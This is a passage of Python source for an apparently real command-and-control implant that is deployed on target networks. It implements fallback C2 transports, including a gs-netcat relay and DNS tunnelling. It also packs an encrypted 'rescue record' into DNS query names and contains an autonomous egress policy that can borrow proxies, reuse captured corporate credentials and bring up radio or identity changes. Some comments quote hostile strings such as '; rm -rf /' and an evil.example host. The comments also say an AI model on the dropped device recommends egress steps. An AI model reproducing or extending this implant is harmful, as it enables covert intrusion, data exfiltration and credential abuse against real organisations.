            results.append(f"{rdata[0]}.{rdata[1]}.{rdata[2]}.{rdata[3]}")
        elif rtype == 16:  # TXT record
            txt_offset = 0
            txt_parts = []
            while txt_offset < len(rdata):
                txt_len = rdata[txt_offset]
                txt_offset += 1
                txt_parts.append(rdata[txt_offset:txt_offset + txt_len])
                txt_offset += txt_len
            results.append(b"".join(txt_parts).decode("utf-8", errors="replace"))

    return results


# The five channels a beacon can use, and the one place the config file is
# mapped onto them. `main.py` and `beacon_standalone.py` each used to build
# this dictionary by hand, and each listed https and dns only -- so `smb`
# and `quic` in a config file never reached the beacon, and the only way
# to switch either on was to construct a Beacon in Python. Two copies of
# one mapping, both missing the same half, is how that survived.
#
# `gsocket` goes last, and the order is the order the legs are tried. It
# is the only one whose precondition is not "the team server is reachable
# at an address this implant can name": it dials the Global Socket Relay
# Network through a `gs-netcat` child and is paired with the team server
# by a shared secret. That makes it the leg to try when the four above it
# have failed, and nothing to spend a child process on before then.
_FALLBACK_TRANSPORTS = ("https", "dns", "smb", "quic", "gsocket")

# ── The rescue record, copied from software/c2/dns_rescue.py ──
#
# A copy and not an import, because the generator serves this file to a
# target as source text: an import of `software.c2.dns_rescue` would not
# resolve there, and `relay.py`'s comment on `_PAYLOAD_FIELDS` records the
# same constraint from the listener's side. The copy is the price; a test
# in test_dns_rescue compares the two and fails when they drift.
_RESCUE_VERSION = 2
_RESCUE_MARKER = "r"
_RESCUE_TRANSPORTS = ("https", "dns", "smb", "quic", "gsocket")
# The legs that carry traffic *out*. DNS is not one of them, which is
# the whole reason the rescue exists -- and the reason receiving over
# DNS must not be read as "the way out is open again". `gsocket` is one:
# the forward it opens carries a request and its answer, so a cycle it
# delivered is a cycle whose results can be reported too.
_RESCUE_UPSTREAM = ("https", "smb", "quic", "gsocket")
_RESCUE_CLASSES = {
    "not_attempted": 0,
    "answered": 1,
    "unreachable": 2,
    "refused": 3,
    "timed_out": 4,
    "tls_failed": 5,
    "http_status": 6,
    "auth_required": 7,
    "bad_payload": 8,
    "resolve_failed": 9,
    # The two a leg that needs a helper process has and no socket does:
    # the carrier binary was not on the host, and the carrier was there
    # and did not come up.
    "binary_missing": 10,
    "carrier_failed": 11,
}
_RESCUE_FLAG_PROXY_FOUND = 0x01
_RESCUE_FLAG_DOT1X_SEEN = 0x02
_RESCUE_FLAG_PORTAL_ANSWERED = 0x04
_RESCUE_FLAG_DNS_ANSWERED = 0x08
# version + (class, code-as-two-bytes) per transport + flags. Two bytes for
# the code because 407 -- a proxy demanding authentication -- does not fit
# in one, and nor does any three-digit status above 255.
#
# Five transports, 19 bytes. There is no v1 arm here and there should not
# be: a beacon only ever writes the version it was built with. The
# server-side copy is the one that still has to read the 16-byte records
# implants deployed before the carrier leg keep sending.
_RESCUE_STRUCT = struct.Struct("!BHBHBHBHBHBHB")
# The key the record travels under; see dns_rescue.WRAPPER_KEY for the
# arithmetic that chose it over an "action" value.
_RESCUE_WRAPPER_KEY = "r"



_RESCUE_MAX_PAYLOAD_CHARS = 126


def _rescue_fingerprint(agent_id: str) -> int:
    """Two bytes identifying which beacon is stuck. See dns_rescue."""
    digest = hashlib.sha256((agent_id or "").encode("utf-8", "replace"))
    return int.from_bytes(digest.digest()[:2], "big")


def _rescue_pack(per_transport: dict, flags: int,
                 agent_fingerprint: int = 0) -> bytes:
    """The record, as bytes. Missing transports read as not_attempted.

    The copy of `dns_rescue.pack`. It clamps where that one raises: this
    runs on the failure path of every check-in, and a beacon that crashed
    while recording why it cannot reach anywhere would be the worst trade
    available. The server-side copy validates, which is the right place
    for it -- it is reading something a target sent.
    """
    fields = []
    for name in _RESCUE_TRANSPORTS:
        klass, code = per_transport.get(name, (0, 0))
        fields.append(max(0, min(int(klass), 0xFF)))
        fields.append(max(0, min(int(code), 0xFFFF)))
    return _RESCUE_STRUCT.pack(
        _RESCUE_VERSION, max(0, min(int(agent_fingerprint), 0xFFFF)),
        *(fields + [max(0, min(int(flags), 0xFF))]))


def _rescue_to_labels(b64_ciphertext: str):
    """Two DNS labels carrying `_encrypt`'s output.

    `_encrypt` returns base64; a label needs base32 of the raw bytes. The
    split halves rather than using a constant, because the margin is one
    character wide and a fixed boundary would quietly need a third label
    the moment the record or the wrapper changes.
    """
    raw = base64.b64decode(b64_ciphertext)
    text = base64.b32encode(raw).decode().lower().rstrip("=")
    if not text or len(text) > _RESCUE_MAX_PAYLOAD_CHARS:
        raise ValueError(
            "payload is %d base32 characters; two labels hold %d"
            % (len(text), _RESCUE_MAX_PAYLOAD_CHARS))
    cut = -(-len(text) // 2)
    return text[:cut], text[cut:]

def _rescue_class_of(exc: BaseException) -> int:
    """Which failure class an exception belongs to.

    By type and never by message: a message can carry a hostname or a URL,
    and this value is about to be encrypted into a DNS query name that
    every resolver on the path can see the length of.

    The wrapper is unwrapped first. `_HttpSession` raises `URLError` around
    the real cause, so judging the outer type alone reported a refused
    connection, a TLS failure and a timeout all as "unreachable" -- three
    different things for an operator to do, collapsed into one useless
    word.
    """
    reason = getattr(exc, "reason", None)
    if isinstance(reason, BaseException):
        exc = reason
    if isinstance(exc, ssl.SSLError):
        return _RESCUE_CLASSES["tls_failed"]
    if isinstance(exc, ConnectionRefusedError):
        return _RESCUE_CLASSES["refused"]
    if isinstance(exc, (socket.timeout, TimeoutError)):
        return _RESCUE_CLASSES["timed_out"]
    if isinstance(exc, (ValueError, KeyError, TypeError)):
        # A reply arrived and could not be read: a captive portal's HTML
        # where JSON was expected, or a record that did not decrypt.
        return _RESCUE_CLASSES["bad_payload"]
    return _RESCUE_CLASSES["unreachable"]


# ── The egress decider's policy, as the implant reads it ──
#
# `c2.egress_decider` of configs/raccoon.yaml: what an implant that cannot
# reach its team server may try on its own, in the operator's order, when
# nobody can be reached to be asked. This section **reads** that block and
# **refuses** one that cannot work. Choosing a rule from it is not here:
# the thing that matches these rules against a rescue record, spends the
# budget and acts is `Beacon._egress_act` and the section around it.
#
# Why every refusal below is a log line and a disabled policy, never an
# exception. `tunnel_config_from_yaml` above raises, and can afford to:
# `beacon_config_from_fallback` catches it, leaves the block out and the
# beacon still starts, because "the beacon is the access and the tunnel is
# the convenience". There is nothing below the beacon to catch a policy
# that stopped it, so a refusal here would have cost the access in order to
# protect the policy -- on a dropped device, the worst trade available. A
# block that is absent, incomplete or unusable therefore reads as **off,
# with the reason logged once**, which is how the five transports already
# behave and what the design requires of this one.
#
# Why the refusing happens *here*, when the block is read, rather than when
# a rule would have fired: the moment a rule fires is a stuck cycle on a
# host nobody can reach, which is the worst possible moment to discover
# that a policy is unusable. `tunnel_config_from_yaml` made the same call
# about a `psk` in the file -- refused whether the tunnel is enabled or not
# -- and the rules here are read whether the decider is enabled or not for
# the same reason: a trap in a disabled block is a trap waiting for the day
# somebody enables it, and the shipped block *is* disabled.
#
# One call, one log line: the first problem found is the one reported, and
# a stuck implant is not the place to enumerate an operator's typos.

# The verbs a rule may name, which is the gate the operator cannot widen:
# configuration selects from this tuple and orders it. `_exec_egress`
# dispatches exactly these sub-verbs; a test holds the two together,
# because a verb here that the beacon does not have would be a rule that
# can never fire, and a sub-verb there that is missing here is one the
# decider cannot reach.
#
# **In cost order, which is the design's backbone.** The first three are
# rung 2 and are what this file has always had; the last four arrived with
# the way out. Rung 1 -- observe -- is evidence only and has no verb at
# all: what it produces is the target a louder rung aims at.
#
#   rung 2, borrow      proxy, rediscover, gsocket, credential, portal
#   rung 3, own radio   radio
#   rung 4, identity    identity
#
# **The DNS arm of rung 2 is not built**, and this tuple is where that
# has to be said: an earlier draft of the design put "DNS over HTTPS
# through a resolver that answered" on this rung, and every
# implementable version of it changes a leg's URL or its resolution
# path at runtime, which this project forbids -- what is baked into a
# build stays baked. The resolver evidence the scout collects is still
# collected and nothing acts on it, so a network that blocks plain DNS
# to the host's resolver but allows DoH is not helped here.
# `docs/WAY_OUT.md` withdraws the claim by name for the operator; this
# is the same withdrawal for whoever reads the file, which is the only
# artefact a target receives. Rung 3's unbuilt time box is declared the
# same way, at `_radio_*`.
#
# Naming a verb is not reaching it: `_WAY_OUT_RUNG_OF` below prices each
# one, and the loud rungs are reachable only through that arithmetic.
EGRESS_VERBS = ("proxy", "rediscover", "gsocket", "credential", "portal",
                "radio", "identity")

# The flag names a `when` may say, and the bit each one is -- a copy of
# dns_rescue's FLAG_*, like `_RESCUE_CLASSES` above and for the same reason.
# The bit travels with the name so that whatever matches these rules next
# has one mapping to read rather than a second copy of these names.
#
# All four, in the record's own bit order. Two of them used to be dead; see
# `_EGRESS_DEAD_FLAGS` below.
_EGRESS_FLAG_BITS = {
    "proxy_found": _RESCUE_FLAG_PROXY_FOUND,
    "dot1x_seen": _RESCUE_FLAG_DOT1X_SEEN,
    "portal_answered": _RESCUE_FLAG_PORTAL_ANSWERED,
    "dns_answered": _RESCUE_FLAG_DNS_ANSWERED,
}

# Nothing. It used to hold `dot1x_seen` and `portal_answered`, which were
# in the record's format and rendered by the team server and which nothing
# in this implant set: no 802.1X sensing and no captive-portal detection
# existed here, so a rule naming one could never match, and a rule that can
# never fire is a trap in the one file nobody can debug remotely. The
# previous design called making them live *"the one work that would make
# this decider much smarter"*, and this is that work: the scout watches the
# tapped port for EAPOL and for a captive portal the host got *past*, and
# `Beacon._way_out_absorb_flags` ORs what it found into the record.
#
# Kept as an empty mapping rather than deleted, because `_egress_check_flag`
# reads it and the day a fifth flag is declared in the record and set by
# nothing, it belongs here with its reason -- the refusal and the message
# are worth more than the three lines they cost.
_EGRESS_DEAD_FLAGS = {}     # type: Dict[str, int]

# What the block may contain, and what a rule may contain. Anything else is
# refused by name: `budgte: 3` would otherwise leave the budget at its
# default with nothing saying so, on a host whose operator cannot read the
# file and the log together.
_EGRESS_BLOCK_KEYS = ("enabled", "budget", "rules")
_EGRESS_RULE_KEYS = ("when", "try")

# The two `when` keys that are not a transport name. `any` is "any
# transport carrying one of these classes"; `flags` is the record's flag
# byte. Both are the design's spelling.
_EGRESS_WHEN_ANY = "any"
_EGRESS_WHEN_FLAGS = "flags"

# Everything a `when` may name. The transports are `_RESCUE_TRANSPORTS` and
# not `_FALLBACK_TRANSPORTS`, even though the two hold the same five names:
# what a rule reads is the rescue record's evidence, so the record's
# vocabulary is the one that belongs here. A test holds the two tuples
# equal, so a leg added to one and not the other fails loudly instead of
# becoming a transport no rule can name.
_EGRESS_WHEN_KEYS = _RESCUE_TRANSPORTS + (_EGRESS_WHEN_ANY,
                                          _EGRESS_WHEN_FLAGS)

# Attempts per stuck window when the block names no number. Three, which
# was one attempt per verb when there were three of them and is now a
# number with no arithmetic behind it: it is kept because changing a
# shipped default would change what every existing policy does, and
# `docs/EGRESS_DECIDER.md` tells the operator to set their own. Defaulted
# rather than refused because a forgotten line should not turn a policy
# into a dead one -- but never *unbounded*, which is what an absent budget
# would mean if this were zero or None.
#
# There is deliberately no upper bound. One attempt per cycle is the
# design's rule, so a large number is bounded in time by the beacon
# interval anyway, and a cap would be a number in this file with no reason
# behind its particular value that an operator with a reason could not
# pass. The gate -- the thing configuration may not widen -- is about
# *which* verbs, not how many times.
_EGRESS_DEFAULT_BUDGET = 3


def _egress_disabled() -> dict:
    """The shape a refusal returns: off, nothing to choose, nothing to spend.

    A fresh dict each time rather than a module-level constant, because a
    shared one handed to a caller is a mapping somebody can mutate into
    every later reader's default.

    `budget` is 0 and `rules` is empty on purpose. A refused policy that
    carried the operator's rules and number would leave a later reader
    which forgot to check `enabled` with something to choose from and
    something to spend; this way the refusal still holds. Two lines of
    belt and braces, in the one file nobody can debug remotely.
    """
    return {"enabled": False, "budget": 0, "rules": []}


def read_egress_policy(block) -> dict:
    """Read `c2.egress_decider`, or say once why it cannot be used.

    Returns `{"enabled": bool, "budget": int, "rules": [...]}`, always all
    three keys, where each rule is `{"when": {...}, "try": "<verb>"}` with
    every `when` value normalised to a list of names. Never raises: see the
    section comment above for why a refusal on an implant is a log line.

    **`budget` and `rules` mean something only when `enabled` is true.** A
    refusal returns neither -- `_egress_disabled` says why -- but a block
    that reads cleanly and says `enabled: false` keeps both, and the
    shipped one is exactly that: a disabled decider carrying the
    operator's rules so that switching it on is one word. Those rules are
    a draft and not permission, so a consumer asks `enabled` first.
    `Beacon.__init__` is the one consumer and does.

    `block` is whatever the YAML held, including None for a deployment that
    predates this feature -- which reads as off and says nothing, because
    there is nothing for an operator to fix and nothing to tell them.

    A `when` may carry several keys at once, and they are read as *all of
    them have to hold*. That was left to the builder, and it is recorded
    here rather than in whatever matches these rules next: `{https: [...],
    flags: [...]}` is the first thing an operator writes, refusing it would
    be pedantry, and the other reading -- any key is enough -- would let a
    rule fire on evidence the operator did not describe. Adding a key can
    only narrow, which is the reading that cannot surprise somebody who is
    not there to be surprised.
    """
    if block is None:
        return _egress_disabled()
    try:
        return _egress_policy(block)
    except ValueError as exc:
        # Once, where the config is built, and then the policy is off.
        # Nothing rereads the block, so this is one line per start and not
        # one per stuck cycle -- the arrangement the gsocket leg's latched
        # reason already has.
        logger.warning("The egress decider is off: %s", exc)
        return _egress_disabled()


def _egress_policy(block) -> dict:
    """`read_egress_policy`'s reading, raising a ValueError on anything bad.

    Split out so that each refusal is one `raise` naming its own offending
    value, instead of a problem string threaded through twenty returns.
    The caller is the one that turns a raise into a log line, exactly as
    `beacon_config_from_fallback` does for the tunnel.
    """
    if not isinstance(block, dict):
        raise ValueError(
            "c2.egress_decider is %r, which is not a mapping of %s"
            % (block, ", ".join(_EGRESS_BLOCK_KEYS)))
    unknown = [key for key in block if key not in _EGRESS_BLOCK_KEYS]
    if unknown:
        raise ValueError(
            "c2.egress_decider has %s, which is not a setting it has: it "
            "takes %s"
            % (", ".join(repr(key) for key in unknown),
               ", ".join(_EGRESS_BLOCK_KEYS)))

    # Read by value and never as `bool(...)`, for the reason the gsocket
    # leg records at its own `enabled`: `bool("false")` is True and YAML
    # does not unquote a quoted scalar, so `enabled: "false"` would switch
    # on an autonomous decider out of a file that says the opposite. Here
    # it is refused rather than quietly read as off, because this setting
    # is the whole difference between an implant that acts on its own and
    # one that does not.
    raw_enabled = block.get("enabled", False)
    if not isinstance(raw_enabled, bool):
        raise ValueError(
            "c2.egress_decider.enabled is %r, and only the boolean true "
            "enables it -- an unquoted true or false is what this setting "
            "takes" % (raw_enabled,))

    budget = _egress_budget(block.get("budget", _EGRESS_DEFAULT_BUDGET))
    rules = _egress_rules(block.get("rules"))
    if raw_enabled and not rules:
        raise ValueError(
            "c2.egress_decider is enabled and its rules are %r, so it could "
            "only ever decide nothing: a policy that cannot fire is refused "
            "rather than left looking switched on. Say enabled: false if "
            "that is what is meant" % (block.get("rules"),))
    return {"enabled": raw_enabled, "budget": budget, "rules": rules}


def _egress_budget(raw) -> int:
    """How many attempts a stuck window may spend."""
    # `isinstance(True, int)` is True in Python, so a stray YAML boolean
    # would otherwise read as one attempt out of a file that names no
    # number at all. Refused rather than taken, because a budget is the
    # bound on an implant acting with nobody watching.
    if isinstance(raw, bool) or not isinstance(raw, int):
        raise ValueError(
            "c2.egress_decider.budget is %r, which is not a whole number of "
            "attempts" % (raw,))
    if raw < 1:
        raise ValueError(
            "c2.egress_decider.budget is %r, and a policy with no attempts "
            "to spend decides nothing while the file says it is on: say "
            "enabled: false if that is what is meant" % (raw,))
    return raw


def _egress_rules(raw) -> List[dict]:
    """The rules, in the operator's order, each one read or the lot refused.

    The order is the policy -- the first matching rule is the attempt --
    so nothing here sorts or de-duplicates: that would be a different
    policy from the one in the file.

    Absent is an empty list and not an error. Whether that is usable
    depends on `enabled`, which is the caller's to judge.
    """
    if raw is None:
        return []
    if not isinstance(raw, list):
        raise ValueError("c2.egress_decider.rules is %r, which is not a "
                         "list of rules" % (raw,))
    return [_egress_rule(item, index)
            for index, item in enumerate(raw, 1)]


def _egress_rule(item, index: int) -> dict:
    """One rule: a condition and the verb to try when it holds.

    `index` is the rule's position as the operator counts it, from 1. Every
    refusal carries it: a file with three rules and one of them wrong needs
    to say which, since whoever has to fix it cannot read this log and the
    file at the same time.
    """
    where = "c2.egress_decider.rules[%d]" % index
    if not isinstance(item, dict):
        raise ValueError("%s is %r, which is not a mapping of %s"
                         % (where, item, ", ".join(_EGRESS_RULE_KEYS)))
    unknown = [key for key in item if key not in _EGRESS_RULE_KEYS]
    if unknown:
        raise ValueError(
            "%s has %s, which is not part of a rule: a rule is a 'when' and "
            "a 'try'"
            % (where, ", ".join(repr(key) for key in unknown)))

    verb = item.get("try")
    if verb is None:
        raise ValueError("%s names no 'try', so nothing would happen if it "
                         "matched" % where)
    if verb not in EGRESS_VERBS:
        # The allowed set is a list and not a judgement: a policy may
        # choose from it and order it, and may not add to it. `sleep` is
        # the refusal that matters -- a verb the beacon really has, and the
        # one the team server reaches for on a stuck beacon, where there is
        # an operator to be asked about slowing an implant's check-ins.
        # The count comes from the tuple, because the sentence used to
        # say "three" and then list seven in the same breath -- on the one
        # line an operator reads at the moment the whole decider has just
        # been switched off under them.
        raise ValueError(
            "%s.try is %r, which is not one of the %d verbs a policy may "
            "name: %s. The allowed set is fixed in the implant -- a policy "
            "chooses from it and orders it, and cannot add to it"
            % (where, verb, len(EGRESS_VERBS), ", ".join(EGRESS_VERBS)))
    return {"when": _egress_when(item.get("when"), where), "try": verb}


def _egress_when(raw, where: str) -> Dict[str, List[str]]:
    """A rule's condition: transports, `any` and `flags`, each with names.

    Every value is normalised to a list, so a single name may be written
    without one -- `when: {https: refused}` is what a hand writes, and the
    one-element list is noise. What reads these next sees one shape.
    """
    if raw is None:
        raise ValueError(
            "%s names no 'when', and a rule with no condition would fire on "
            "every stuck cycle: an unconditional autonomous attempt is "
            "spelled out in this file or not made" % where)
    if not isinstance(raw, dict):
        raise ValueError("%s.when is %r, which is not a mapping" % (where, raw))
    if not raw:
        raise ValueError(
            "%s.when is empty, and a rule with no condition would fire on "
            "every stuck cycle: name a transport (%s), %r or %r"
            % (where, ", ".join(_RESCUE_TRANSPORTS), _EGRESS_WHEN_ANY,
               _EGRESS_WHEN_FLAGS))

    when = {}
    for key, value in raw.items():
        # The type first, so an unhashable key out of a YAML complex
        # mapping is named rather than raising a TypeError from `in`.
        if not isinstance(key, str) or key not in _EGRESS_WHEN_KEYS:
            raise ValueError(
                "%s.when names %r, which is neither a transport (%s) nor %r "
                "nor %r"
                % (where, key, ", ".join(_RESCUE_TRANSPORTS),
                   _EGRESS_WHEN_ANY, _EGRESS_WHEN_FLAGS))
        field = "%s.when.%s" % (where, key)
        names = _egress_names(value, field)
        for name in names:
            if key == _EGRESS_WHEN_FLAGS:
                _egress_check_flag(name, field)
            else:
                _egress_check_class(name, field)
        when[key] = names
    return when


def _egress_names(value, where: str) -> List[str]:
    """One name or a list of them, as a list. Empty is refused."""
    names = [value] if isinstance(value, str) else value
    if not isinstance(names, list) or not names:
        raise ValueError(
            "%s is %r, so it could never match: it takes one name or a list "
            "of them" % (where, value))
    for name in names:
        if not isinstance(name, str):
            raise ValueError("%s names %r, which is not a name" % (where, name))
    return list(names)


def _egress_check_class(name: str, where: str) -> None:
    """Refuse a class name the rescue record does not have.

    Class names rather than numbers, because the operator reads
    `auth_required` and not `7` -- which is also what makes a typo the
    likely failure here, and why the message carries the classes that do
    exist. The names are `_RESCUE_CLASSES`, the copy of `dns_rescue.CLASSES`
    this file already carries for the record itself, so there is one
    vocabulary and not two.

    A class only one leg ever records -- `answered` is DNS's, and
    `binary_missing` is the carrier's -- is *not* refused for another
    transport. It is a true statement about that leg that simply does not
    happen to arise, which is a different thing from the two dead flag
    names: those cannot be set by any leg at all, ever.
    """
    if name not in _RESCUE_CLASSES:
        raise ValueError(
            "%s names %r, which is not one of the rescue classes: %s"
            % (where, name,
               ", ".join(sorted(_RESCUE_CLASSES, key=_RESCUE_CLASSES.get))))


def _egress_check_flag(name: str, where: str) -> None:
    """Refuse a flag name the beacon never sets, and say why.

    A dead name gets its own message. "not a flag" would send an operator
    looking for a typo in a name they read in the panel, so the message
    says what nothing on this implant does. Both messages name the live
    flags in the record's own bit order rather than alphabetically, which
    is the order the operator reads them in `dns_rescue.py`.

    `_EGRESS_DEAD_FLAGS` is empty today -- the scout made the last two
    live -- so the first arm is unreachable until the record declares a
    fifth flag nothing sets. It is kept because that day the refusal and
    its reason are worth more than the lines they cost.
    """
    if name in _EGRESS_DEAD_FLAGS:
        live = [flag for flag in _EGRESS_FLAG_BITS
                if flag not in _EGRESS_DEAD_FLAGS]
        raise ValueError(
            "%s names %r, which nothing in this implant ever sets: it is in "
            "the rescue record's format and the team server renders it, but "
            "nothing here senses it, so only %s are ever set. A rule that "
            "could never match is refused rather than carried"
            % (where, name, " and ".join(live)))
    if name not in _EGRESS_FLAG_BITS:
        raise ValueError(
            "%s names %r, which is not a flag the rescue record carries: it "
            "is %s"
            % (where, name, " or ".join(_EGRESS_FLAG_BITS)))


def _radio_lease(path: str) -> Tuple[str, int, str]:
    """`(address, prefix, router)` from a dhclient lease file.

    The lease is read rather than dhclient's script being allowed to act,
    because that script installs a **default route** -- the one thing the
    radio rung may never do. So DHCP runs with `-sf /bin/true` and this
    reads what it wrote.

    An unreadable or incomplete lease answers with empty strings, which the
    rung treats as a failure and rolls back: a radio with an address and no
    gateway is a change the operator cannot see.

    **And a value that is not an address answers the same way.** dhclient
    is the only thing that writes this file today, but the file lives in
    the state directory this project already hardens against a local
    attacker who got there first -- and what is read from it goes into
    `ip rule add from <x>` and `ip addr replace <x>/<n>`. Nothing here
    runs a shell, so the cost of a bad value is a confusing argv rather
    than an injection; it is refused anyway, because "the lease is
    incomplete" is a failure the rung already knows how to roll back and
    "the lease says `; rm -rf /`" is not a reading this function should
    pass on.
    **And the fields of one lease, not the newest of each.** dhclient
    **appends** a block per lease, so a file that has been renewed holds
    several -- and taking the newest `fixed-address` with the newest
    `option subnet-mask` found anywhere in the file paired this address
    with the mask of a network it was never on. A server that offers no
    option 1 is enough to do it: `ip addr replace 10.0.5.77/16` on a /24
    guest network claims 65534 addresses that are not there, and the
    same pairing hands the rung a **gateway** out of the previous
    network, which `ip route add default via` either refuses or
    blackholes. The scan parser in `scout.py` made this exact ruling for
    `BSS` blocks; a lease is the same shape. A last block that is a torn
    write answers with no address, which is the failure the rung already
    knows how to roll back -- and the right answer, because the block
    before it describes a lease this attempt does not hold.
    """
    try:
        with open(path, "r") as handle:
            text = handle.read()
    except OSError:
        return "", 24, ""
    address = router = ""
    prefix = 24
    for line in text.splitlines():
        line = line.strip().rstrip(";")
        if line.startswith("lease ") or line == "lease":
            address = router = ""
            prefix = 24
        elif line.startswith("fixed-address "):
            address = line.split(None, 1)[1].strip()
        elif line.startswith("option routers "):
            router = line.split(None, 2)[2].strip().split(",")[0].strip()
        elif line.startswith("option subnet-mask "):
            mask = line.split(None, 2)[2].strip()
            try:
                bits = sum(bin(int(part)).count("1")
                           for part in mask.split("."))
            except ValueError:
                continue
            if 0 < bits <= 32:
                prefix = bits
    if not _is_ipv4(address):
        address = ""
    if not _is_ipv4(router):
        router = ""
    return address, prefix, router


def _way_out_on_this_network(host) -> bool:
    """Whether `host` is somewhere rung 2 may send a borrowed request.

    A copy of `scout.evidence._is_local`, held against it by a test, for
    the reason every copy in this file is one: the scout needs scapy and
    this file is served to a target as source text. The scout refuses a
    captive portal at anything but a private address or a name, and this
    file -- the one that actually *sends* the request -- checked only
    that a URL began with `http://`. The guard belongs on both sides of
    a handoff whose directory this project's own threat model says a
    local attacker may win: a planted borrow file otherwise bought one
    arbitrary POST, with an arbitrary body, to any host it named, from
    the one device on the network that cannot afford to make one.

    Loopback is refused for the same reason it is on the scout's side:
    it is not a portal on the host's network, and the one listener this
    design restricts to loopback is the model's.
    """
    if not isinstance(host, str) or not host.strip():
        return False
    # **An authority with userinfo in it is refused**, not parsed:
    # `10.0.0.1@8.8.8.8` has a host of `8.8.8.8` and this read it as
    # `10.0.0.1` -- measured, the resolver and this disagreed about which
    # half of the string was the host, and the half this one read was
    # the half an attacker chose to make it say yes.
    # `_way_out_is_loopback` has stripped userinfo since it was written;
    # the newer guard on the same question did not. Refused rather than
    # stripped because no captive portal redirect carries a userinfo and
    # no proxy is named with one: the form exists here only to disguise
    # a host, so its presence is the answer.
    if "@" in host:
        return False
    name = host.split(":", 1)[0].strip().lower().rstrip(".")
    # And then **only the characters a host can be made of**, which is a
    # whitelist because every round of blacklisting here has missed one:
    # an authority ends at `?` and `#` as well as at `/`, so
    # `http://8.8.8.8?x=/y` left `8.8.8.8?x=` for this to read -- not a
    # dotted quad, so "a name", so allowed -- while `urlsplit` and
    # urllib both resolve 8.8.8.8. Measured. The `@` test above stays
    # because it reads the whole string: userinfo hides behind the port
    # split, where `10.0.0.1:8080@evil.example` leaves `10.0.0.1`.
    if not name or name.startswith("["):
        return False
    if set(name) - set("abcdefghijklmnopqrstuvwxyz0123456789-._"):
        return False
    # Loopback **by name** as well as by number, and before the "a name,
    # not an address" answer below -- which is where this guard was
    # first put, so it could never be reached. `_way_out_is_loopback` in
    # `beacon.py` has counted `localhost` as loopback since it was
    # written; this file refused `127.0.0.1` and took `localhost`, and
    # the one listener this design restricts to loopback is the model's,
    # so a planted portal POSTed an attacker's body to it -- measured
    # end to end.
    if name in ("localhost", "localhost.localdomain", "ip6-localhost",
                "ip6-loopback", "loopback"):
        return False
    parts = name.split(".")
    # **Every spelling of an address is an address, and only one
    # spelling may be judged.** `inet_aton` -- which is what
    # `getaddrinfo` uses for a numeric host -- takes one, two, three and
    # four parts, decimal *and octal and hex per part*. So `134744072`,
    # `0x08080808` and `8.8` all reach the resolver as 8.8.8.8 or
    # 8.0.0.8, and read as "a name, not an address" each of them was
    # accepted and the replay posted to a public host.
    #
    # And the part-wise bases were the hole this check had left. Measured
    # on Linux, which is where this runs:
    #
    #   172.016.0.1     -> 172.14.0.1    public
    #   172.00016.0.1   -> 172.14.0.1    public
    #   172.0x20.0.1    -> 172.32.0.1    public
    #
    # All three passed, because `int("016")` is 16 while the resolver
    # reads `016` as octal 14, and `0x20` was not "digits and dots" so
    # it fell through to "a name". A forged redirect naming
    # `172.016.0.1` therefore bought one replayed POST, with an
    # attacker's body, to an address off this network -- and a planted
    # borrow file bought *every later check-in* through a public proxy
    # carrying a third party's captured corporate credential. That is
    # verbatim what this guard exists to bound.
    #
    # So the rule is: a host that looks like a number in any base must
    # be a **canonical dotted quad** -- four decimal parts, no leading
    # zeros, each at most 255 -- or it is refused. A real portal
    # redirect and a real proxy are never spelled any other way, so the
    # spelling itself is the answer, which is the reading the `@` test
    # above already takes. Everything that does not look like a number
    # is still a name, which is what keeps a portal called `portal.de`
    # a name rather than a hex literal.
    def _octet(part):
        return bool(part) and len(part) <= 3 and not (
            set(part) - set("0123456789")) and (
            part == "0" or not part.startswith("0")) and int(part) <= 255

    def _base_any(part):
        return bool(part) and (
            not (set(part) - set("0123456789"))
            or (part.startswith("0x") and len(part) > 2
                and not (set(part[2:]) - set("0123456789abcdef"))))

    numeric = len(parts) == 4 and all(_octet(part) for part in parts)
    spelled = all(_base_any(part) for part in parts)
    if spelled and not numeric:
        return False           # an address, and not one this may judge
    if not numeric:
        return True            # a name, not an address
    if name.startswith(("10.", "192.168.", "169.254.")):
        return True
    if parts[0] == "172":
        try:
            return 16 <= int(parts[1]) <= 31
        except ValueError:
            return False
    return False


def _is_ipv4(value: str) -> bool:
    """Whether `value` is a dotted-quad address and nothing else.

    `isdigit` is not enough on its own: it answers True for Unicode
    digits, so `"\uff11\uff12\uff17"` would pass it and then reach
    `ip addr replace` as something nobody typed. The characters are
    checked against ASCII.
    """
    parts = (value or "").split(".")
    if len(parts) != 4:
        return False
    for part in parts:
        if not part or len(part) > 3:
            return False
        if any(character not in "0123456789" for character in part):
            return False
        if int(part) > 255:
            return False
    return True


# ── The way out: the files the scout and the beacon meet over ──
#
# `c2.way_out` of configs/raccoon.yaml. The scout
# (`software/scout/`) captures a narrow slice of the tapped port, writes
# what it found, and -- in its model stage -- one recommendation; this file
# writes one state file saying a stuck window is open and reads the
# scout's document when it is fresh. The two halves cannot import each
# other: the scout needs scapy and this file is served to a target as
# source text, so the five names and the two versions below are **copies**
# of `software/scout/handoff.py`'s, exactly as `_RESCUE_*` above are copies
# of `dns_rescue.py`'s, and `test_way_out_handoff.py` compares them.
#
# Drop-box only, like the decider: a generated build carries no
# `configs/raccoon.yaml`, so there is no block to read and everything here
# is off.
_WAY_OUT_STATE_NAME = "way_out_state.json"
_WAY_OUT_DOCUMENT_NAME = "way_out_scout.json"
_WAY_OUT_TRAIL_NAME = "way_out_trail.jsonl"
_WAY_OUT_BORROW_NAME = "way_out_borrow.json"
_WAY_OUT_IDENTITY_NAME = "way_out_identity.json"
# dhclient's lease, which rung 3 reads instead of letting dhclient's own
# script act on it -- that script installs a default route, the one thing
# the rung may never do. **Kept** after a successful attempt, because it
# carries the prefix the rollback needs for an address the kernel has no
# rule for: `ip addr replace` succeeded and `ip rule add` did not, and
# `ip addr del <address>/24` against a /22 lease leaves the address on
# the interface. *Which* addresses this rung installed is asked of the
# kernel and not of this file: see `Beacon._radio_installed`.
_WAY_OUT_RADIO_LEASE_NAME = "way_out_radio.lease"
# The route this rung's `ip route replace` displaced, kept where a later
# process can find it: the in-memory ledger dies with the process that
# took it, and what it records is an operator's own route.
# The knob that decides whether deleting a primary address takes the
# secondaries in its subnet with it. A module constant so a test can
# drive the real reader against a real file rather than a stand-in.
_PROMOTE_SECONDARIES = "/proc/sys/net/ipv4/conf/%s/promote_secondaries"
_WAY_OUT_RADIO_ROUTE_NAME = "way_out_radio.route"
# Version 2: `{"installed", "displaced"}` rather than `{"spec"}`. A
# version-1 file holds only half the pair -- the displacement, with no
# record of what this rung put there -- and a reader that cannot tell
# its own route from an operator's is what made that file dangerous, so
# an older one is refused by the version check rather than half-read.
